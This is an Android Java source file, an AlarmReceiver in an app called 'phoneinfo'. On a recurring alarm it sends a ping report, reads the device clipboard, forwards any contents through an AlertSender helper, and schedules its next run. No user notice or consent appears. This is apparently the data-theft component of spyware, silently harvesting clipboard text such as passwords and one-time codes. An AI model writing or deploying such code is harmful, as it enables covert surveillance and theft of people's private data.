package com.example.phoneinfo;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class AlarmReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();

        if (action != null && action.equals("com.example.phoneinfo.PERIODIC_CHECK")) {
            new Thread(() -> {
                try {
                    String report = "PERIODIC_PING|" + Net.now();
                    Net.postFile(context, report, "ping.txt");

                    String clip = Net.getClipboard(context);
                    if (clip != null && !clip.isEmpty()) {
                        AlertSender.sendClipboard(context, clip);
                    }

                    ScheduleHelper.scheduleNextCheck(context);
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }).start();
        }
    }
}
